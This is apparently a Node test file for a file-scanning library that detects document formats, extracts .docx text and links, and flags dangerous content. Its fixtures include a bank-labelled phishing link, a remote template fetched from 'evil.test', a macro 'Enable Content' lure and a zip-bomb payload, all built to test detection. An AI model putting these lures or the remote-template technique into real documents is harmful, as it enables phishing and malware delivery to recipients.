import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { deflateRawSync } from "node:zlib";
import { classifyFile, detectFormat } from "../src/lib/file-scan/detect";
import { extractDocx } from "../src/lib/file-scan/docx";
import { FileScanError, MAX_SCAN_FILE_BYTES, type Extraction } from "../src/lib/file-scan/types";

const bytes = (...n: number[]) => new Uint8Array(n);
const PDF = new TextEncoder().encode("%PDF-1.7\n");

/** Penulis ZIP minimal untuk membuat fixture .docx. */
function zip(files: Record<string, string>): Uint8Array {
  const local: Buffer[] = [];
  const central: Buffer[] = [];
  let offset = 0;
  for (const [name, content] of Object.entries(files)) {
    const n = Buffer.from(name);
    const raw = Buffer.from(content);
    const data = deflateRawSync(raw);
    const h = Buffer.alloc(30);
    h.writeUInt32LE(0x04034b50, 0); h.writeUInt16LE(8, 8); h.writeUInt32LE(data.length, 18); h.writeUInt32LE(raw.length, 22); h.writeUInt16LE(n.length, 26);
    const c = Buffer.alloc(46);
    c.writeUInt32LE(0x02014b50, 0); c.writeUInt16LE(8, 10); c.writeUInt32LE(data.length, 20); c.writeUInt32LE(raw.length, 24); c.writeUInt16LE(n.length, 28); c.writeUInt32LE(offset, 42);
    local.push(h, n, data);
    central.push(c, n);
    offset += 30 + n.length + data.length;
  }
  const cd = Buffer.concat(central);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0); end.writeUInt16LE(Object.keys(files).length, 10); end.writeUInt32LE(cd.length, 12); end.writeUInt32LE(offset, 16);
  return new Uint8Array(Buffer.concat([...local, cd, end]));
}
const p = (t: string) => `<w:p><w:r><w:t xml:space="preserve">${t}</w:t></w:r></w:p>`;
const docXml = (body: string) => `<?xml version="1.0"?><w:document><w:body>${body}</w:body></w:document>`;
const text = (t: string, extra: Partial<Extraction> = {}): Extraction => ({ kind: "pdf", text: t, links: [], findings: [], limitations: [], complete: true, usedOcr: false, ...extra });

describe("deteksi jenis file", () => {
  it("mengenali magic bytes", () => {
    assert.equal(detectFormat(PDF), "pdf");
    assert.equal(detectFormat(bytes(0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a)), "png");
    assert.equal(detectFormat(bytes(0xff, 0xd8, 0xff, 0xe0)), "jpg");
  });
  it("menolak program, .doc lama, jenis lain, file kosong, dan file terlalu besar", () => {
    for (const [name, b] of [
      ["foto.jpg", bytes(0x4d, 0x5a, 0, 0)],
      ["undangan.apk", bytes(0x50, 0x4b, 3, 4)],
      ["lama.doc", bytes(0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1)],
      ["arsip.zip", bytes(0x50, 0x4b, 3, 4)],
      ["kosong.pdf", bytes()],
      ["besar.pdf", new Uint8Array(MAX_SCAN_FILE_BYTES + 1)],
    ] as const) assert.throws(() => classifyFile(name, b), FileScanError, name);
  });
  it("menandai ekstensi yang tidak sesuai isi", () => {
    assert.equal(classifyFile("laporan.docx", PDF).findings[0]?.id, "extension-mismatch");
    assert.equal(classifyFile("laporan.pdf", PDF).findings.length, 0);
    assert.equal(classifyFile("foto.jpg", bytes(0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a)).findings.length, 0);
  });
});

describe("pembaca Word", () => {
  it("membaca teks, entitas, header, dan tautan tersembunyi", async () => {
    const r = await extractDocx(zip({
      "word/document.xml": docXml(p("Biaya A &amp; B") + `<w:p><w:hyperlink r:id="rId5"><w:r><w:t>www.bankresmi.co.id</w:t></w:r></w:hyperlink></w:p>`),
      "word/header1.xml": `<w:hdr>${p("Kop surat")}</w:hdr>`,
      "word/_rels/document.xml.rels": `<Relationships><Relationship Id="rId5" Type="http://x/relationships/hyperlink" Target="http://jahat.xyz/login?a=1&amp;b=2" TargetMode="External"/></Relationships>`,
    }));
    assert.match(r.text, /Biaya A & B/);
    assert.match(r.text, /Kop surat/);
    assert.deepEqual(r.links, [{ url: "http://jahat.xyz/login?a=1&b=2", label: "www.bankresmi.co.id" }]);
      });
  it("menandai macro dan template eksternal sebagai berbahaya", async () => {
    const macro = await extractDocx(zip({ "word/document.xml": docXml(p("Tekan Enable Content untuk membaca dokumen ini")), "word/vbaProject.bin": "x" }));
    assert.ok(macro.findings.some((f) => f.severity === "HIGH"), "temuan berbahaya pada macro");
    const tpl = await extractDocx(zip({
      "word/document.xml": docXml(p("Dokumen penting untuk Anda baca")),
      "word/_rels/settings.xml.rels": `<Relationships><Relationship Id="r1" Type="http://x/attachedTemplate" Target="http://evil.test/t.dotm" TargetMode="External"/></Relationships>`,
    }));
    assert.ok(tpl.findings.some((f) => f.severity === "HIGH"), "temuan berbahaya pada tpl");
  });
  it("menolak ZIP biasa dan file rusak", async () => {
    await assert.rejects(extractDocx(zip({ "a.txt": "halo" })), FileScanError);
    await assert.rejects(extractDocx(bytes(0x50, 0x4b, 3, 4, 1, 2, 3)), FileScanError);
  });
  it("menolak bagian yang mengembang berlebihan (zip bomb)", async () => {
    await assert.rejects(extractDocx(zip({ "word/document.xml": "a".repeat(16 * 1024 * 1024) })), /terlalu besar/);
  });
});
